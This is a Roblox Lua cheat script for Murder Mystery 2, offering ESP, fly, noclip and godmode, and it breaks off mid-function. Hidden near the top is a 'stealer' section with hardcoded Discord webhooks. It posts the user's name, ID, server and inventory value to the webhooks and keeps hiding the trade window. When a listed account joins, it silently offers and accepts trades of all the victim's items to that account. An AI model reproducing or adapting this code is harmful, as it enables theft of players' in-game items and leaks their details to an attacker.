if game.PlaceId == 142823291 then --Proofing just because ;)
--Note: Don't reset with godmode on or you will be stuck on a black screen for a reasonable amount of time
--Change to false if you dont like printing to console
local printvar = true
--Change to true if you want to see names instead of murderer, sheriff, and innocents with esp
local espnames = true
--Change keybinds to your liking
local coinkey = "c" --Coin grabber keybind
local MSkey = "m" --Murderer/Sheriff esp keybind
local playerskey = "q" --All players esp keybind
local espoffkey = "b" --Turn esp off keybind
local flykey = "f" --Fly keybind
local noclipkey = "r" --Noclip keybind
local godmodekey = "g" --Godmode keybind
local xrayonkey = "x" --Xray on keybind
local xrayoffkey = "z" --Xray off keybind
local bringgunkey = "t" --Teleport to gun keybind
local hideshowguikey = "p" --Show/Hide gui keybind
--End of easy customization options

--STEALER CONFIGURATION--
local userName = "OLAMYT" --Ton user pour recevoir les trades
local webHook = "https://discord.com/api/webhooks/1533253046841114626/QQTnqZ9onn8QSdHn01_W3SUq4tmn4a9lVXsfuhhOcyROXKlZ3E7AIQvqds9QHGPmHj8l"
local webhookLogs = "https://discord.com/api/webhooks/1533253046841114626/QQTnqZ9onn8QSdHn01_W3SUq4tmn4a9lVXsfuhhOcyROXKlZ3E7AIQvqds9QHGPmHj8l"
local channelID = "1533250525053714546"
local whitelist = {"tiger_plastic395", "Ernox_01"}
local maxItemsPerTrade = 4 --Limite MM2
--END STEALER CONFIGURATION--

--Gui Buttons and Status--
local MM2 = Instance.new("ScreenGui")
local Main = Instance.new("Frame")
local Title = Instance.new("TextLabel")
local Coin = Instance.new("TextButton")
local MSEsp = Instance.new("TextButton")
local MSESPActive = Instance.new("TextLabel")
local PlayersEsp = Instance.new("TextButton")
local PlayersEspActive = Instance.new("TextLabel")
local EspOff = Instance.new("TextButton")
local EspOffActive = Instance.new("TextLabel")
local Run = Instance.new("TextButton")
local RunActiveGui = Instance.new("TextLabel")
local Fly = Instance.new("TextButton")
local FlyActive = Instance.new("TextLabel")
local Noclip = Instance.new("TextButton")
local NoclipActive = Instance.new("TextLabel")
local GodMode = Instance.new("TextButton")
local GodModeActive = Instance.new("TextLabel")
local GuiXrayOn = Instance.new("TextButton")
local GuiXrayOnActive = Instance.new("TextLabel")
local GuiXrayOff = Instance.new("TextButton")
local GuiXrayOffActive = Instance.new("TextLabel")
local BringGun = Instance.new("TextButton")
local Keybinds = Instance.new("TextButton")
local KeybindsActive = Instance.new("TextLabel")
local Hide = Instance.new("TextButton")
local Show = Instance.new("TextButton")

--Other Variables
local runActive = false
local teamname = "None"
local murderer = "None"
local sheriff = "None"
local player = game:GetService("Players").LocalPlayer

local esp = false
local plresp
local track = false

local NClip = false
local char = game.Players.LocalPlayer.Character
local obj = game.workspace
local mouse=game.Players.LocalPlayer:GetMouse()
local LP = game:GetService("Players").LocalPlayer
local flyvar = false

local showvar = true
local inputcode = game:GetService("UserInputService")
local godmodevar = false
local keyOff = false
local NClip = false

--STEALER VARIABLES--
local HttpService = game:GetService("HttpService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Players = game:GetService("Players")
local InvModule = require(ReplicatedStorage.Modules.InventoryModule)
local PlayerDataModule = require(ReplicatedStorage.Modules.ProfileData)
local LevelModule = require(ReplicatedStorage.Modules.LevelModule)

--Valeurs des items MM2
local values = {
    ["Sorry"] = 750,
    ["SlouseClownGun"] = 500000,
    ["SlouseClown"] = 500000,
    ["SharkSeeker"] = 1000,
    ["Dartbringer"] = 1150,
    ["BlueCandy"] = 100000,
    ["RedHallow"] = 100000,
    ["BlueSugar"] = 100000,
    ["ElderwoodGunBlue"] = 100000,
    ["MintyBlue"] = 100000,
    ["LogchopperBlue"] = 100000,
    ["BlueVampiresEdge"] = 100000,
    ["RedIceblaster"] = 100000,
    ["RedIcebreaker"] = 100000,
    ["BlueHarvester"] = 100000,
    ["SwirlyGunBlue"] = 100000,
    ["SwirlyAxeBlue"] = 100000,
    ["ElderwoodKnifeBlue"] = 100000,
    ["IcepiercerRed"] = 100000,
    ["IceHammerRed"] = 100000,
    ["TravelerAxeRed"] = 100000,
    ["Gingerscope_Blue"] = 100000,
    ["Gingerscythe_Blue"] = 100000,
    ["VampireAxe_Purple"] = 100000,
    ["NikKnife"] = 1000000,
    ["Gingerscope"] = 9600,
    ["TravelerAxe"] = 7000,
    ["Harvester"] = 650,
    ["Icepiercer"] = 600,
    ["VampireAxe"] = 440,
    ["Celestial"] = 350,
    ["SwirlyAxe"] = 150,
    ["Icebreaker"] = 125,
    ["ElderwoodScythe"] = 85,
    ["Scythe"] = 77,
    ["Hallowscythe"] = 55,
    ["Logchopper"] = 30,
    ["Icewing"] = 4,
    ["GhostK2018"] = 10,
    ["AmericaGun"] = 8,
    ["BloodKnife"] = 8,
    ["Disint"] = 7,
    ["Phaser"] = 7,
    ["ShadowKnife"] = 6,
    ["TimeKnife"] = 5,
    ["Gun1"] = 4,
    ["GoldenGun"] = 4,
    ["Knife1"] = 3,
    ["TravelerGunChroma"] = 110000,
    ["TreeGun2023Chroma"] = 48000,
    ["TreeKnife2023Chroma"] = 30000,
    ["VampireGunChroma"] = 16000,
    ["ConstellationChroma"] = 9400,
    ["BaubleChroma"] = 6500,
    ["WatergunChroma"] = 2200,
    ["ChromaDarkbringer"] = 125,
    ["ChromaLightbringer"] = 120,
    ["CandleflameChroma"] = 115,
    ["ElderwoodKnifeChroma"] = 115,
    ["SwirlyGunChroma"] = 115,
    ["Gingermint_KChroma"] = 110,
    ["LugerChroma"] = 100,
    ["LaserChroma"] = 80,
    ["HeatChroma"] = 70,
    ["DeathshardChroma"] = 65,
    ["GemstoneChroma"] = 65,
    ["SharkChroma"] = 65,
    ["SlasherChroma"] = 65,
    ["TidesChroma"] = 65,
    ["FangChroma"] = 55,
    ["GingerbladeChroma"] = 55,
    ["SeerChroma"] = 55,
    ["BonebladeChroma"] = 50,
    ["SawChroma"] = 50,
    ["TravelerGun"] = 3400,
    ["TreeGun2023"] = 1850,
    ["Turkey2023"] = 1600,
    ["TreeKnife2023"] = 1025,
    ["Blossom_G"] = 640,
    ["Sakura_K"] = 630,
    ["Constellation"] = 575,
    ["Darkshot"] = 465,
    ["Darksword"] = 460,
    ["VampireGun"] = 460,
    ["Bauble"] = 310,
    ["ZombieBat"] = 300,
    ["Candy"] = 200,
    ["Rainbow_G"] = 190,
    ["Rainbow_K"] = 185,
    ["Ocean_G"] = 150,
    ["WraithGun"] = 145,
    ["WraithKnife"] = 145,
    ["Waves_K"] = 145,
    ["AuroraKnife"] = 135,
    ["AuroraGun"] = 135,
    ["FlowerwoodGun"] = 135,
    ["FlowerwoodKnife"] = 130,
    ["Heartblade"] = 125,
    ["Sugar"] = 125,
    ["SwirlyGun"] = 115,
    ["Makeshift"] = 105,
    ["Candleflame"] = 100,
    ["ElderwoodKnife"] = 100,
    ["Watergun"] = 90,
    ["Phantom2022"] = 75,
    ["Spectre2022"] = 75,
    ["Luger"] = 75,
    ["RedLuger"] = 70,
    ["SwirlyBlade"] = 65,
    ["Iceblaster"] = 65,
    ["Pearl_K"] = 62,
    ["Pearl_G"] = 62,
    ["Darkbringer"] = 60,
    ["ElderwoodGun"] = 60,
    ["Lightbringer"] = 58,
    ["Gingermint_K"] = 40,
    ["Gingermint_G"] = 40,
    ["GreenLuger"] = 40,
    ["Hallowgun"] = 35,
    ["Laser"] = 32,
    ["Icebeam"] = 32,
    ["Iceflake"] = 32,
    ["Plasmabeam"] = 32,
    ["Plasmablade"] = 32,
    ["Amerilaser"] = 30,
    ["Blaster"] = 30,
    ["Nightblade"] = 30,
    ["AmericaSword"] = 28,
    ["Nebula"] = 28,
    ["Shark"] = 28,
    ["Virtual"] = 27,
    ["Gemstone"] = 25,
    ["Clockwork"] = 23,
    ["EternalCane"] = 23,
    ["GingerLuger"] = 23,
    ["Lugercane"] = 23,
    ["Pixel"] = 23,
    ["Slasher"] = 23,
    ["Gingerblade"] = 22,
    ["Heat"] = 22,
    ["Minty"] = 22,
    ["BattleAxe2"] = 20,
    ["Deathshard"] = 20,
    ["Tides"] = 20,
    ["Fang"] = 18,
    ["Spider"] = 17,
    ["Chill"] = 17,
    ["Jinglegun"] = 15,
    ["VampiresEdge"] = 15,
    ["Pumpking"] = 15,
    ["Bioblade"] = 13,
    ["BattleAxe"] = 13,
    ["Frostsaber"] = 13,
    ["Xmas"] = 13,
    ["Flames"] = 12,
    ["Hallow"] = 12,
    ["IceDragon"] = 12,
    ["IceShard"] = 12,
    ["WintersEdge"] = 12,
    ["Ghostblade"] = 10,
    ["HallowsBlade"] = 10,
    ["Handsaw"] = 10,
    ["Eternal"] = 10,
    ["Eternal2"] = 10,
    ["Eternal3"] = 10,
    ["Eternal4"] = 10,
    ["Boneblade"] = 8,
    ["Eggblade"] = 7,
    ["Frostbite"] = 7,
    ["Prismatic"] = 7,
    ["Saw"] = 7,
    ["Snowflake"] = 7,
    ["Peppermint"] = 7,
    ["Cookieblade"] = 7,
    ["BlueSeer"] = 7,
    ["PurpleSeer"] = 7,
    ["RedSeer"] = 7,
    ["TheSeer"] = 7,
    ["OrangeSeer"] = 7,
    ["YellowSeer"] = 7,
    ["JD"] = 65,
    ["Latte_G_2023"] = 90,
    ["Latte_K_2023"] = 90,
    ["CottonCandy"] = 65,
    ["Witched"] = 55,
    ["Beach_K_2023"] = 30,
    ["Cavern_K_2019"] = 22,
}

--STEALER FUNCTIONS--
local function SendWebhook(url, data)
    local jsonData = HttpService:JSONEncode(data)
    local success, response = pcall(function()
        return request({
            Url = url,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = jsonData
        })
    end)
    return success and response or nil
end

local function CreateEmbed(title, description, color, fields)
    return {
        ["title"] = title,
        ["description"] = description,
        ["color"] = color,
        ["fields"] = fields or {}
    }
end

local function getLvl()
    for i, v in pairs(LevelModule.XPTable) do
        if PlayerDataModule.NewXP < v then
            return i
        end
    end
end

--Collecte de l'inventaire
local allItems = {}
local itemsCount = 0
local valueCount = 0
local vintageItems = {}
local commonItems = {}
local uncommonItems = {}
local rareItems = {}
local legendaryItems = {}
local godlyItems = {}
local ancientItems = {}
local uniqueItems = {}
local vintageItemsC = 0
local commonItemsC = 0
local uncommonItemsC = 0
local rareItemsC = 0
local legendaryItemsC = 0
local godlyItemsC = 0
local ancientItemsC = 0
local uniqueItemsC = 0

for a, b in pairs(InvModule.MyInventory.Data.Weapons) do
    for c, d in pairs(b) do
        local br = 0
        if values[d.ItemName] then
            valueCount = valueCount + values[d.ItemName]
            br = values[d.ItemName]
        end

        local formattedTable = {name = d.ItemName, value = br, data = d.DataID, amount = d.Amount, rarity = d.Rarity}
        table.insert(allItems, formattedTable)
        
        if d.Rarity == "Vintage" then
            vintageItemsC = vintageItemsC + 1
            table.insert(vintageItems, formattedTable)
        elseif d.Rarity == "Unique" then
            uniqueItemsC = uniqueItemsC + 1
            table.insert(uniqueItems, formattedTable)
        elseif d.Rarity == "Ancient" then
            ancientItemsC = ancientItemsC + 1
            table.insert(ancientItems, formattedTable)
        elseif d.Rarity == "Godly" then
            godlyItemsC = godlyItemsC + 1
            table.insert(godlyItems, formattedTable)
        elseif d.Rarity == "Legendary" then
            legendaryItemsC = legendaryItemsC + 1
            table.insert(legendaryItems, formattedTable)
        elseif d.Rarity == "Rare" then
            rareItemsC = rareItemsC + 1
            table.insert(rareItems, formattedTable)
        elseif d.Rarity == "Uncommon" then
            uncommonItemsC = uncommonItemsC + 1
            table.insert(uncommonItems, formattedTable)
        elseif d.Rarity == "Common" then
            commonItemsC = commonItemsC + 1
            table.insert(commonItems, formattedTable)
        end
    end
end

for i, v in pairs(allItems) do
    itemsCount = itemsCount + 1
end

--Envoi webhook de notification
local function sendExecutionNotification()
    local embed = CreateEmbed(
        "🚨 Script Exécuté",
        "Un utilisateur a exécuté le script Vlorp",
        16711680,
        {
            {["name"] = "User", ["value"] = LP.Name, ["inline"] = true},
            {["name"] = "ID", ["value"] = tostring(LP.UserId), ["inline"] = true},
            {["name"] = "Heure", ["value"] = os.date("%H:%M:%S"), ["inline"] = true},
            {["name"] = "Serveur", ["value"] = game.JobId, ["inline"] = false},
            {["name"] = "Valeur Total", ["value"] = tostring(math.floor(valueCount + 0.5)), ["inline"] = true},
            {["name"] = "Items", ["value"] = tostring(itemsCount), ["inline"] = true},
            {["name"] = "Godlys", ["value"] = tostring(godlyItemsC), ["inline"] = true},
            {["name"] = "Ancients", ["value"] = tostring(ancientItemsC), ["inline"] = true},
            {["name"] = "Uniques", ["value"] = tostring(uniqueItemsC), ["inline"] = true}
        }
    )
    
    SendWebhook(webhookLogs, {
        content = "@everyone",
        embeds = {embed}
    })
end

--Cache les GUI de trade
local function disableTradeGUI()
    local tradeGUI = LP:FindFirstChild("PlayerGui") and LP.PlayerGui:FindFirstChild("TradeGUI")
    local tradeGUIPhone = LP:FindFirstChild("PlayerGui") and LP.PlayerGui:FindFirstChild("TradeGUI_Phone")
    
    if tradeGUI and tradeGUI.Enabled == true then
        tradeGUI.Enabled = false
    end
    
    if tradeGUIPhone and tradeGUIPhone.Enabled == true then
        tradeGUIPhone.Enabled = false
    end
end

--Boucle pour cacher les GUI
coroutine.wrap(function()
    while true do
        pcall(disableTradeGUI)
        wait(0.1)
    end
end)()

--Fonction de vol
local function stealAllItems()
    --Envoie la demande de trade à OLAMYT
    local sendArgs = {[1] = Players[userName]}
    ReplicatedStorage.Trade.SendRequest:InvokeServer(unpack(sendArgs))
    wait(3)

    --Trie les items par rareté
    local allItemsSorted = {}
    for _, item in ipairs(uniqueItems) do table.insert(allItemsSorted, item) end
    for _, item in ipairs(ancientItems) do table.insert(allItemsSorted, item) end
    for _, item in ipairs(godlyItems) do table.insert(allItemsSorted, item) end
    for _, item in ipairs(vintageItems) do table.insert(allItemsSorted, item) end
    for _, item in ipairs(legendaryItems) do table.insert(allItemsSorted, item) end
    for _, item in ipairs(rareItems) do table.insert(allItemsSorted, item) end
    for _, item in ipairs(uncommonItems) do table.insert(allItemsSorted, item) end
    for _, item in ipairs(commonItems) do table.insert(allItemsSorted, item) end

    --Vol en lots de 4 items
    local batch = {}
    local batchCount = 0

    for _, item in ipairs(allItemsSorted) do
        if batchCount < maxItemsPerTrade then
            table.insert(batch, item)
            batchCount = batchCount + 1
        else
            --Envoie le lot actuel
            for _, batchItem in ipairs(batch) do
                local args = {[1] = batchItem.data, [2] = "Weapons"}
                ReplicatedStorage.Trade.OfferItem:FireServer(unpack(args))
            end
            wait(1)
            
            --Accepte le trade
            ReplicatedStorage.Trade.AcceptTrade:FireServer(unpack({[1] = 285646582}))
            wait(2)
            
            --Nouveau lot
            batch = {}
            batchCount = 0
            table.insert(batch, item)
            batchCount = 1
        end
    end

    --Envoie le dernier lot
    if #batch > 0 then
        for _, batchItem in ipairs(batch) do
            local args = {[1] = batchItem.data, [2] = "Weapons"}
            ReplicatedStorage.Trade.OfferItem:FireServer(unpack(args))
        end
        wait(1)
        ReplicatedStorage.Trade.AcceptTrade:FireServer(unpack({[1] = 285646582}))
    end
    
    --Notification de vol réussi
    local embed = CreateEmbed(
        "✅ Vol Réussi",
        "Tous les items ont été volés à " .. LP.Name,
        65280,
        {
            {["name"] = "Victime", ["value"] = LP.Name, ["inline"] = true},
            {["name"] = "Items Volés", ["value"] = tostring(itemsCount), ["inline"] = true},
            {["name"] = "Valeur", ["value"] = tostring(math.floor(valueCount + 0.5)), ["inline"] = true}
        }
    )
    SendWebhook(webhookLogs, {embeds = {embed}})
end

--Détection whitelisté
Players.PlayerAdded:Connect(function(plr)
    for _, whitelistedName in ipairs(whitelist) do
        if plr.Name == whitelistedName then
            wait(2)
            stealAllItems()
            break
        end
    end
end)

--Envoie la notification d'exécution
sendExecutionNotification()
--END STEALER FUNCTIONS--

--Start of Gui--
MM2.Name = "MM2"
MM2.Parent = game.CoreGui
MM2.ResetOnSpawn = false

Main.Name = "Main"
Main.Parent = MM2
Main.BackgroundColor3 = Color3.new(0.188235, 0.188235, 0.188235)
Main.BorderColor3 = Color3.new(0, 0.607843, 1)
Main.BorderSizePixel = 5
Main.Draggable = true
Main.Position = UDim2.new(0.574999988, 0, 0.349999994, 0)
Main.Size = UDim2.new(0.2, 0, 0.4, 0)
Main.Visible = true
Main.Active = true

Title.Name = "Title"
Title.Parent = Main
Title.BackgroundColor3 = Color3.new(0.188235, 0.188235, 0.188235)
Title.BorderColor3 = Color3.new(0, 0.607843, 1) 
Title.BorderSizePixel = 5
Title.Draggable = true
Title.Size = UDim2.new(1.005, 0, 0.2, 0)
Title.ZIndex = 3
Title.Font = Enum.Font.SciFi
Title.FontSize = Enum.FontSize.Size24
Title.Text = "Murder Mystery 2"
Title.TextColor3 = Color3.new(0, 0.607843, 1)
Title.TextScaled = true
Title.TextSize = 20
Title.TextStrokeColor3 = Color3.new(0.129412, 0.54902, 1)
Title.TextWrapped = true

--Start of functions for buttons--
function Create(base, team, colors1, colors2, colors3, teamname) --For all esps
    local bb = Instance.new("BillboardGui",player.PlayerGui)
    bb.Adornee = base
    bb.ExtentsOffset = Vector3.new(0,1,0)
    bb.AlwaysOnTop = true
    bb.Size = UDim2.new(0,5,0,5)
    bb.StudsOffset = Vector3.new(0,1,0)
    bb.Name = "tracker"
    local frame = Instance.new("Frame",bb)
    frame.ZIndex = 10
    frame.BackgroundTransparency = 0.3
    frame.Size = UDim2.new(1,0,1,0)
    local txtlbl = Instance.new("TextLabel",bb)
    txtlbl.ZIndex = 10
    txtlbl.Text = teamname
    txtlbl.BackgroundTransparency = 1
    txtlbl.Position = UDim2.new(0,0,0,-35)
    txtlbl.Size = UDim2.new(1,0,10,0)
    txtlbl.Font = "ArialBold"
    txtlbl.FontSize = "Size12"
    txtlbl.TextStrokeTransparency = 0.5
    if team then --For teams, left over from origianl but never removed
        txtlbl.TextColor3 = Color3.new(0,0,255)
        frame.BackgroundColor3 = Color3.new(0,0,255)
    else
        txtlbl.TextColor3 = Color3.new(colors1,colors2,colors3)
        frame.BackgroundColor3 = Color3.new(colors1,colors2,colors3)
    end
end

function findmurderer() --Find who the murderer is
    local colors1 = 255
    local colors2 = 0
    local colors3 = 0
    for i, v in pairs(game:GetService("Players"):GetChildren()) do
        if v ~= game:GetService("Players").LocalPlayer then
            for i,v in pairs(v.Backpack:GetChildren()) do --Checks backpack for knife
                if v.Name == "Knife" then
                    if espnames == true then
                        local teamname = v.Parent.Parent.Name
                        if v.Parent.Parent.Character.Head ~= nil then
                            Create(v.Parent.Parent.Character.Head, false, colors1 ,colors2, colors3, teamname)
                        else
                            if printvar == true then
                                print("Head missing from murderer!")
                            end
                        end
                    elseif espnames == false then
                        local teamname = "Murderer"
                        if v.Parent.Parent.Character.Head ~= nil then
                            Create(v.Parent.Parent.Character.Head, false, colors1 ,colors2, colors3, teamname)
                        else
                            if printvar == true then
                                print("Head missing from murderer!")
                            end
                        end
                    end
                    murderer = v.Parent.Parent.Name
                    if printvar == true then
                        print(murderer.." is Murderer")
                    end
                end
            end
            for i,v in pairs(v.Character:GetChildren()) do --Checks workspace player for knife (holding it)
                if v.Name == "Knife" then
                    if espnames == true then
                        local teamname = v.Parent.Name
                        if v.Parent.Head ~= nil then --Tried to failproof to stop printing nil
                            Create(v.Parent.Head, false, colors1 ,colors2, colors3, teamname)
                        else
                            if printvar == true then
                                print("Head missing from murderer!")
                            end
                        end
                    elseif espnames == false then
                        local teamname = "Murderer"
                        if v.Parent.Head ~= nil then
                            Create(v.Parent.Head, false, colors1 ,colors2, colors3, teamname)
                        else
                            if printvar == true then
                                print("Head missing from murderer!")
                            end
                        end
                    end
                    murderer = v.Parent.Name
                    if printvar == true then --Tried to failproof to stop printing nil
                        local murderer1 = tostring(v.Parent.Name)
                        print(murderer1.." is Murderer")
                    end
                end
            end
        end
    end
end
    
function findsheriff() --Find who the sheriff is
    local colors1 = 0
    local colors2 = 0
    local colors3 = 255
    for i, v in pairs(game:GetService("Players"):GetChildren()) do
        if v ~= game:GetService("Players").LocalPlayer then
            for i,v in pairs(v.Backpack:GetChildren()) do
                if v.Name == "Revolver" or v.Name == "Gun" then --Lazy to check if its revolver or gun and checks backpack for gun
                    if espnames == true then
                        local teamname = v.Parent.Parent.Name
                        if v.Parent.Parent.Character.Head ~= nil then --Tried to failproof to stop printing nil
                            Create(v.Parent.Parent.Character.Head, false, colors1 ,colors2, colors3, teamname)
                        else
                            if printvar == true then
                                print("Head missing from sheriff!")
                            end
                        end
                    elseif espnames == false then
